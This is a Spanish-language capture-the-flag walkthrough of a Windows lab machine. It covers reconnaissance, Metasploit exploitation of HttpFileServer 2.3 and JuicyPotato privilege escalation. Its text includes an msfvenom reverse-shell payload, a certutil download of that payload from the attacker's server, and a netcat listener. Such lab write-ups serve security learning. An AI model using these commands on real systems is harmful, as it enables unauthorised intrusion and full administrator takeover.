<img width="792" alt="image" src="https://github.com/user-attachments/assets/e62db9d6-ece5-47b6-8a51-1974b918f571">

Comenzamos con un **netdiscover -i eth0 -r 192.168.1.0/24** descubrimos la máquina que corre con la mac **08** así sabremos cual es la máquina victima de VirtualBox

<img width="392" alt="image" src="https://github.com/user-attachments/assets/165af004-5e91-460c-aaaa-8a47d5899d71">


Ahora realizamos un **nmap -p- --open -sS -sC -sV --min-rate 2000 -n -vvv -Pn 192.168.1.167** descubriendo sus puertos


<img width="199" alt="image" src="https://github.com/user-attachments/assets/af336037-aa1b-4cec-921e-d3e5feccb449">


Ahora veremos que corre por el puerto 80 desde nuestro navegador, donde descubrimos una web y un panel de login


<img width="318" alt="image" src="https://github.com/user-attachments/assets/66316933-7a9d-4a79-b749-f498e5590f71">


y en la parte inferior vemos que corre un **httpfileserver 2.3**


<img width="128" alt="image" src="https://github.com/user-attachments/assets/2edb9c90-5e11-47aa-bc4d-c51a0d0acdfe">

Abrimos el **msfconsole** y buscamos este servicio **search "httpfileserver 2.3**


<img width="470" alt="image" src="https://github.com/user-attachments/assets/d2e50406-f8cf-4135-8a18-4cdb24f3f49d">



Configuramos el **Rhosts** y verificamos el resto de opciones que esten bien configuradas y le damos a **run**


<img width="439" alt="image" src="https://github.com/user-attachments/assets/bd770756-6b35-41c9-b479-b73238f151d6">


Ahora que tenemos el **meterpreter** iniciamos una **shell** para poder trabajar con la máquina victima **shell**


<img width="285" alt="image" src="https://github.com/user-attachments/assets/94093d93-d711-4a68-9149-1084a10dec90">


Hacemos un **dir** y descubrimos la **user.flag**


<img width="233" alt="image" src="https://github.com/user-attachments/assets/61d52d1d-b384-454b-9416-2d1d16305b35">


Ahora tras ver que no podemos acceder a la carpeta del usuario **administrador** usaré **juicypotato.exe** para la escalada.
primero lo descargamos de github y lo compartimos **python -m http.server 8001**

<img width="444" alt="image" src="https://github.com/user-attachments/assets/b161b438-3963-4638-ac50-8b234a1bf2ed">
<img width="352" alt="image" src="https://github.com/user-attachments/assets/b0b52c70-2545-4930-855d-148bc46520b9">

Ahora creamos con msfvenom una reverse-shell **msfvenom -p windows/shell_reverse_tcp LHOST=192.168.1.151 LPORT=1234 -f exe -o virus.exe**


<img width="474" alt="image" src="https://github.com/user-attachments/assets/64233683-bba4-495b-883c-fd4746da4aaa">
<img width="403" alt="image" src="https://github.com/user-attachments/assets/db8dad87-d26e-4c09-a930-601eb8b17f45">


Ahora nos lo pasamos a windows con el comando **certutil -split -urlcache -f http://nuestraip:nuestropuerto/nuestro exploit.exe**


<img width="298" alt="image" src="https://github.com/user-attachments/assets/3deae520-68b8-454b-9a16-6c0d7eba2b10">
<img width="251" alt="image" src="https://github.com/user-attachments/assets/910b5a9b-1894-48f3-b824-5700f5e5f2a0">

Ahora que tenemos todo preparado para la escalada, ponemos nuestra máquina en "escucha" con **nc -nlvp1234**


<img width="137" alt="image" src="https://github.com/user-attachments/assets/6c72305c-45a3-4be2-83ee-0e0a3d3ee775">


Ahora en windows debemos ejecutar **juicypotato.exe -l 1234 -p virus.exe -t * -c**


<img width="320" alt="image" src="https://github.com/user-attachments/assets/a8b1caa6-2674-46ca-a078-d010daf9b841">


Ahora tenemos la **reverse-shell**, donde somos ya **administrador**


<img width="286" alt="image" src="https://github.com/user-attachments/assets/6bcfa341-fc5a-4de0-8a43-3cec790c12a8">
<img width="124" alt="image" src="https://github.com/user-attachments/assets/b86f4f36-a828-4505-986f-a2e8b4d7cf87">


Ahora buscamos la **root.flag**, que se encuentra en **C:\Users\Administrador\desktop**


<img width="242" alt="image" src="https://github.com/user-attachments/assets/0ced94bd-52f0-4576-968c-a9a175d381de">
<img width="189" alt="image" src="https://github.com/user-attachments/assets/6cb27ff2-7f4b-45a1-aeb9-38eae08094ef">
























